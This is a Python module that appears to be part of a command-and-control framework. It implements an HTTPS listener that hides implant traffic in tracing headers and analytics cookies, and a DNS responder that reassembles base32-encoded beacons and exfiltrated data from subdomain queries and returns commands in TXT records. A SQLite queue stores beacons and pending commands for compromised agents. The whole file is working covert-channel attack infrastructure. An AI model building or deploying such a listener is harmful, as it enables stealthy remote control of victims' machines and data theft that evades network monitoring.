"""Covert C2 listener primitives: HTTPS covert endpoint + DNS responder."""

from __future__ import annotations

import base64
import contextlib
import json
import logging
import socket
import sqlite3
import struct
import threading
import time
from pathlib import Path
from typing import Any

from c2.protocol import C2Message, C2Protocol, MessageType

logger = logging.getLogger(__name__)

_COVERT_HEADERS = [
    "X-Request-ID",
    "X-Correlation-ID",
    "X-Trace-Id",
    "ETag",
    "X-Amzn-Trace-Id",
    "X-Cloud-Trace-Context",
]

_DNS_TYPE_A = 1
_DNS_TYPE_TXT = 16
_DNS_CLASS_IN = 1
_DNS_MAX_TXT = 255

_C2_SCHEMA = (
    """
    CREATE TABLE IF NOT EXISTS c2_beacons (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        agent_id TEXT DEFAULT '',
        channel TEXT NOT NULL,
        msg_type TEXT DEFAULT 'b',
        payload TEXT DEFAULT '{}',
        remote TEXT DEFAULT '',
        created_at REAL NOT NULL
    )
    """,
    """
    CREATE INDEX IF NOT EXISTS idx_c2_beacons_created
        ON c2_beacons(created_at DESC)
    """,
    """
    CREATE TABLE IF NOT EXISTS c2_commands (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        agent_id TEXT NOT NULL,
        command_id TEXT DEFAULT '',
        action TEXT NOT NULL,
        parameters TEXT DEFAULT '{}',
        created_at REAL NOT NULL,
        delivered_at REAL
    )
    """,
    """
    CREATE INDEX IF NOT EXISTS idx_c2_commands_pending
        ON c2_commands(agent_id, delivered_at)
    """,
)


def _b32_decode(value: str) -> bytes:
    text = value.upper()
    text += "=" * ((8 - len(text) % 8) % 8)
    return base64.b32decode(text)


def _decode_qname(packet: bytes, offset: int = 12) -> tuple[str, int]:
    labels: list[str] = []
    pos = offset
    while pos < len(packet):
        length = packet[pos]
        pos += 1
        if length == 0:
            break
        if length & 0xC0 == 0xC0:
            if pos >= len(packet):
                break
            pointer = ((length & 0x3F) << 8) | packet[pos]
            pos += 1
            if pointer < len(packet):
                sub, _ = _decode_qname(packet, pointer)
                if sub:
                    labels.append(sub)
            break
        labels.append(packet[pos : pos + length].decode("ascii", errors="replace"))
        pos += length
    return ".".join(labels), pos


def _txt_answer(qname: str, text: str) -> bytes:
    raw = text.encode("utf-8")[:_DNS_MAX_TXT]
    rdata = bytes([len(raw)]) + raw
    # NAME pointer to question at offset 12, TYPE TXT, CLASS IN, TTL 0
    return b"\xc0\x0c" + struct.pack("!HHIH", _DNS_TYPE_TXT, _DNS_CLASS_IN, 0, len(rdata)) + rdata


def _empty_response(packet: bytes, qname_offset: int = 12) -> bytes:
    if len(packet) < 12:
        return b""
    txn = packet[:2]
    question = packet[12 : qname_offset + 4]
    # QR=1, AA=1, RD copied, RA=0, RCODE=0
    flags = 0x8400 | (struct.unpack("!H", packet[2:4])[0] & 0x0100)
    header = txn + struct.pack("!HHHHH", flags, 1, 0, 0, 0)
    return header + question


def _txt_response(packet: bytes, qname_offset: int, txt_records: list[str]) -> bytes:
    if len(packet) < 12:
        return b""
    txn = packet[:2]
    question = packet[12 : qname_offset + 4]
    flags = 0x8400 | (struct.unpack("!H", packet[2:4])[0] & 0x0100)
    header = txn + struct.pack("!HHHHH", flags, 1, len(txt_records), 0, 0)
    answers = b"".join(_txt_answer("", rec) for rec in txt_records)
    return header + question + answers


class C2Store:
    """SQLite-backed C2 beacon log + pending command queue."""

    def __init__(self, db_path: str) -> None:
        self.db_path = str(Path(db_path).expanduser())
        Path(self.db_path).parent.mkdir(parents=True, exist_ok=True)
        self._init_schema()

    def _connect(self) -> sqlite3.Connection:
        conn = sqlite3.connect(self.db_path, timeout=10)
        conn.row_factory = sqlite3.Row
        return conn

    def _init_schema(self) -> None:
        with self._connect() as conn:
            for stmt in _C2_SCHEMA:
                conn.execute(stmt)

    def store_beacon(
        self,
        agent_id: str,
        channel: str,
        msg_type: str,
        payload: dict[str, Any] | None,
        remote: str = "",
        timestamp: float | None = None,
    ) -> int:
        with self._connect() as conn:
            cursor = conn.execute(
                "INSERT INTO c2_beacons (agent_id, channel, msg_type, payload, remote, created_at) "
                "VALUES (?, ?, ?, ?, ?, ?)",
                (
                    agent_id or "",
                    channel,
                    msg_type,
                    json.dumps(payload or {}, default=str),
                    remote,
                    float(timestamp if timestamp is not None else time.time()),
                ),
            )
            return int(cursor.lastrowid or 0)

    def list_beacons(self, limit: int = 200, agent_id: str | None = None) -> list[dict[str, Any]]:
        limit = max(1, min(int(limit), 1000))
        sql = "SELECT * FROM c2_beacons"
        params: list[Any] = []
        if agent_id:
            sql += " WHERE agent_id = ?"
            params.append(agent_id)
        sql += " ORDER BY created_at DESC, id DESC LIMIT ?"
        params.append(limit)
        with self._connect() as conn:
            rows = conn.execute(sql, params).fetchall()
        out = []
        for row in rows:
            d = dict(row)
            try:
                d["payload"] = json.loads(d.get("payload") or "{}")
            except (json.JSONDecodeError, TypeError):
                d["payload"] = {}
            out.append(d)
        return out

    def enqueue_command(
        self,
        agent_id: str,
        action: str,
        parameters: dict[str, Any] | None = None,
        command_id: str = "",
    ) -> dict[str, Any]:
        now = time.time()
        with self._connect() as conn:
            cursor = conn.execute(
                "INSERT INTO c2_commands (agent_id, command_id, action, parameters, created_at) "
                "VALUES (?, ?, ?, ?, ?)",
                (
                    agent_id or "",
                    command_id,
                    action,
                    json.dumps(parameters or {}, default=str),
                    now,
                ),
            )
            row_id = int(cursor.lastrowid or 0)
        return {
            "id": row_id,
            "agent_id": agent_id or "",
            "command_id": command_id or f"c2-{row_id}",
            "action": action,
            "parameters": parameters or {},
            "created_at": now,
        }

    def pop_pending_commands(self, agent_id: str, limit: int = 6) -> list[dict[str, Any]]:
        limit = max(1, min(int(limit), 50))
        now = time.time()
        with self._connect() as conn:
            rows = conn.execute(
                "SELECT * FROM c2_commands WHERE delivered_at IS NULL "
                "AND (agent_id = ? OR agent_id = '') "
                "ORDER BY id ASC LIMIT ?",
                (agent_id or "", limit),
            ).fetchall()
            ids = [row["id"] for row in rows]
            if ids:
                placeholders = ",".join("?" for _ in ids)
                conn.execute(
                    f"UPDATE c2_commands SET delivered_at = ? WHERE id IN ({placeholders})",
                    [now, *ids],
                )
        out = []
        for row in rows:
            d = dict(row)
            try:
                d["parameters"] = json.loads(d.get("parameters") or "{}")
            except (json.JSONDecodeError, TypeError):
                d["parameters"] = {}
            out.append(d)
        return out

    def list_commands(self, limit: int = 200) -> list[dict[str, Any]]:
        with self._connect() as conn:
            rows = conn.execute(
                "SELECT * FROM c2_commands ORDER BY created_at DESC, id DESC LIMIT ?",
                (max(1, min(int(limit), 1000)),),
            ).fetchall()
        out = []
        for row in rows:
            d = dict(row)
            try:
                d["parameters"] = json.loads(d.get("parameters") or "{}")
            except (json.JSONDecodeError, TypeError):
                d["parameters"] = {}
            out.append(d)
        return out

    def stats(self) -> dict[str, Any]:
        with self._connect() as conn:
            beacons = conn.execute("SELECT COUNT(*) FROM c2_beacons").fetchone()[0]
            pending = conn.execute(
                "SELECT COUNT(*) FROM c2_commands WHERE delivered_at IS NULL"
            ).fetchone()[0]
            agents = conn.execute(
                "SELECT COUNT(DISTINCT agent_id) FROM c2_beacons WHERE agent_id != ''"
            ).fetchone()[0]
        return {
            "beacons_total": int(beacons),
            "commands_pending": int(pending),
            "agents_seen": int(agents),
        }


class CovertHandler:
    """Decodes HTTPS-covert requests and returns queued C2 commands."""

    def __init__(self, config: dict[str, Any]) -> None:
        self._config = config or {}
        db_path = str(
            self._config.get("c2_db_path")
            or self._config.get("bridge_db_path")
            or self._config.get("captures_db")
            or "./data/captures.db"
        )
        self.store = C2Store(db_path)
        key_hex = str(
            self._config.get("c2_shared_key") or self._config.get("shared_key") or ""
        ).strip()
        shared_key = bytes.fromhex(key_hex) if key_hex else None
        self.protocol = C2Protocol(shared_key=shared_key)

    def decode_token(self, token: str) -> C2Message | None:
        if not token:
            return None
        token = token.strip().strip('"')
        if not token:
            return None
        return self.protocol.decode(token.encode("utf-8"))

    def _extract_token(self, headers: Any, query: dict[str, Any], body: Any) -> str:
        for name in _COVERT_HEADERS:
            value = headers.get(name) or headers.get(name.lower())
            if value:
                return str(value)
        cookie = headers.get("cookie") or headers.get("Cookie") or ""
        if cookie:
            for part in cookie.split(";"):
                key, _, val = part.strip().partition("=")
                if key in ("_ga", "_gid", "sid", "session"):
                    return val.strip()
        for key in ("_r", "r", "session_id", "data", "d", "token"):
            if query.get(key):
                return str(query[key])
        if isinstance(body, dict):
            for key in ("session_id", "data", "_r", "token", "payload"):
                if body.get(key):
                    return str(body[key])
        elif isinstance(body, str) and body.strip():
            return body.strip()
        return ""

    def process_message(
        self, msg: C2Message, remote: str = "", channel: str = "https_covert"
    ) -> list[C2Message]:
        self.store.store_beacon(
            msg.agent_id,
            channel,
            msg.msg_type.value,
            msg.payload,
            remote=remote,
            timestamp=msg.timestamp,
        )
        if msg.msg_type not in (
            MessageType.BEACON,
            MessageType.COMMAND,
            MessageType.RESPONSE,
            MessageType.EXFIL,
        ):
            return []
        queued = self.store.pop_pending_commands(msg.agent_id or "", limit=len(_COVERT_HEADERS))
        commands: list[C2Message] = []
        for row in queued:
            commands.append(
                C2Message(
                    msg_type=MessageType.COMMAND,
                    agent_id=msg.agent_id,
                    msg_id=str(row.get("command_id") or f"c2-{row['id']}"),
                    payload={
                        "action": row.get("action", ""),
                        "parameters": row.get("parameters", {}),
                        "command_id": str(row.get("command_id") or f"c2-{row['id']}"),
                    },
                )
            )
        return commands

    async def handle_http(self, request: Any) -> Any:
        from starlette.responses import Response

        body: Any = None
        if request.method == "POST":
            content_type = request.headers.get("content-type", "")
            raw = await request.body()
            if "json" in content_type and raw:
                try:
                    body = json.loads(raw.decode("utf-8"))
                except (UnicodeDecodeError, json.JSONDecodeError):
                    body = raw.decode("utf-8", errors="replace")
            elif raw:
                body = raw.decode("utf-8", errors="replace")
        token = self._extract_token(request.headers, dict(request.query_params), body)
        msg = self.decode_token(token)
        if msg is None:
            return Response(content=b"", status_code=200)
        remote = request.client.host if getattr(request, "client", None) else ""
        commands = self.process_message(msg, remote=remote, channel="https_covert")
        headers: dict[str, str] = {}
        for name, command in zip(_COVERT_HEADERS, commands, strict=False):
            headers[name] = self.protocol.encode(command).decode("utf-8", errors="replace")
        return Response(content=b"", status_code=200, headers=headers)


class DNSResponder:
    """UDP DNS responder decoding DNSTunnel beacons and serving TXT commands."""

    def __init__(
        self,
        db_path: str,
        domain: str = "c2.local",
        host: str = "0.0.0.0",
        port: int = 5353,
        shared_key: bytes | None = None,
    ) -> None:
        self.store = C2Store(db_path)
        self.domain = (domain or "c2.local").strip(".").lower()
        self.host = host
        self.port = int(port)
        self.protocol = C2Protocol(shared_key=shared_key)
        self._sock: socket.socket | None = None
        self._thread: threading.Thread | None = None
        self._stop_event = threading.Event()
        self._chunks: dict[str, dict[str, Any]] = {}
        self._lock = threading.Lock()
        self._beacons_seen = 0
        self._commands_served = 0

    @property
    def running(self) -> bool:
        return bool(self._thread and self._thread.is_alive())

    def start(self) -> None:
        if self.running:
            return
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        sock.bind((self.host, self.port))
        sock.settimeout(0.5)
        self._sock = sock
        self._stop_event.clear()
        self._thread = threading.Thread(target=self._serve, name="DNSResponder", daemon=True)
        self._thread.start()
        logger.info(
            "C2 DNS responder started on %s:%s for zone %s",
            self.host,
            self.port,
            self.domain,
        )

    def stop(self) -> None:
        self._stop_event.set()
        if self._sock is not None:
            with contextlib.suppress(OSError):
                self._sock.close()
            self._sock = None
        if self._thread is not None and self._thread.is_alive():
            self._thread.join(timeout=3)
        self._thread = None

    def _serve(self) -> None:
        while not self._stop_event.is_set():
            sock = self._sock
            if sock is None:
                break
            try:
                packet, addr = sock.recvfrom(4096)
            except TimeoutError:
                continue
            except OSError:
                break
            try:
                response = self.handle_packet(packet, addr[0])
                if response:
                    sock.sendto(response, addr)
            except Exception as exc:
                logger.debug("DNS responder error: %s", exc)

    def _prefix_labels(self, qname: str) -> list[str] | None:
        name = qname.strip(".").lower()
        if not self.domain:
            return name.split(".") if name else []
        if name == self.domain:
            return []
        suffix = "." + self.domain
        if not name.endswith(suffix):
            return None
        prefix = name[: -len(suffix)]
        if not prefix:
            return []
        return prefix.split(".")

    def _record_message(self, msg: C2Message, remote: str = "", channel: str = "dns") -> None:
        self.store.store_beacon(
            msg.agent_id,
            channel,
            msg.msg_type.value,
            msg.payload,
            remote=remote,
            timestamp=msg.timestamp,
        )
        self._beacons_seen += 1

    def handle_packet(self, packet: bytes, remote: str = "") -> bytes | None:
        if len(packet) < 12:
            return None
        qname, qname_end = _decode_qname(packet, 12)
        if qname_end + 4 > len(packet):
            return None
        qtype, _qclass = struct.unpack("!HH", packet[qname_end : qname_end + 4])
        prefixes = self._prefix_labels(qname)
        if prefixes is None:
            return _empty_response(packet, qname_end)

        # <agent_id...>.<session_id>.cmd.<domain> (TXT command poll)
        if qtype == _DNS_TYPE_TXT and len(prefixes) >= 3 and prefixes[-1] == "cmd":
            agent_id = ".".join(prefixes[:-2])
            rows = self.store.pop_pending_commands(agent_id, limit=8)
            txt_records: list[str] = []
            for row in rows:
                cmd_id = str(row.get("command_id") or f"c2-{row['id']}")
                msg = C2Message(
                    msg_type=MessageType.COMMAND,
                    agent_id=agent_id,
                    msg_id=cmd_id,
                    payload={
                        "action": row.get("action", ""),
                        "parameters": row.get("parameters", {}),
                        "command_id": cmd_id,
                    },
                )
                encoded = self.protocol.encode(msg).decode("utf-8", errors="replace")
                if len(encoded) <= _DNS_MAX_TXT:
                    txt_records.append(encoded)
                    self._commands_served += 1
            return _txt_response(packet, qname_end, txt_records)

        if not prefixes:
            return _empty_response(packet, qname_end)

        # Chunked transfer: <chunks...>.<index>.<total>.<session>.<domain>
        if len(prefixes) >= 4 and prefixes[-3].isdigit() and prefixes[-2].isdigit():
            index = int(prefixes[-3])
            total = int(prefixes[-2])
            session = prefixes[-1]
            try:
                chunk = _b32_decode("".join(prefixes[:-3]))
            except Exception:
                return _empty_response(packet, qname_end)
            if total <= 0 or index < 0 or index >= total or total > 4096:
                return _empty_response(packet, qname_end)
            with self._lock:
                entry = self._chunks.setdefault(session, {"total": total, "parts": {}})
                entry["parts"][index] = chunk
                if len(entry["parts"]) == total:
                    blob = b"".join(entry["parts"][i] for i in range(total))
                    self._chunks.pop(session, None)
                else:
                    blob = b""
            if blob:
                chunk_msg = self.protocol.decode(blob)
                if chunk_msg is not None:
                    self._record_message(chunk_msg, remote=remote)
            return _empty_response(packet, qname_end)

        # Normal message: <base32...>.<msg_type>.<session>.<domain>
        if len(prefixes) >= 2 and prefixes[-2] in {t.value for t in MessageType}:
            try:
                payload = _b32_decode("".join(prefixes[:-2]))
            except Exception:
                return _empty_response(packet, qname_end)
            normal_msg = self.protocol.decode(payload)
            if normal_msg is not None:
                self._record_message(normal_msg, remote=remote)
        return _empty_response(packet, qname_end)

    def stats(self) -> dict[str, Any]:
        return {
            "running": self.running,
            "host": self.host,
            "port": self.port,
            "domain": self.domain,
            "beacons_seen": self._beacons_seen,
            "commands_served": self._commands_served,
        }
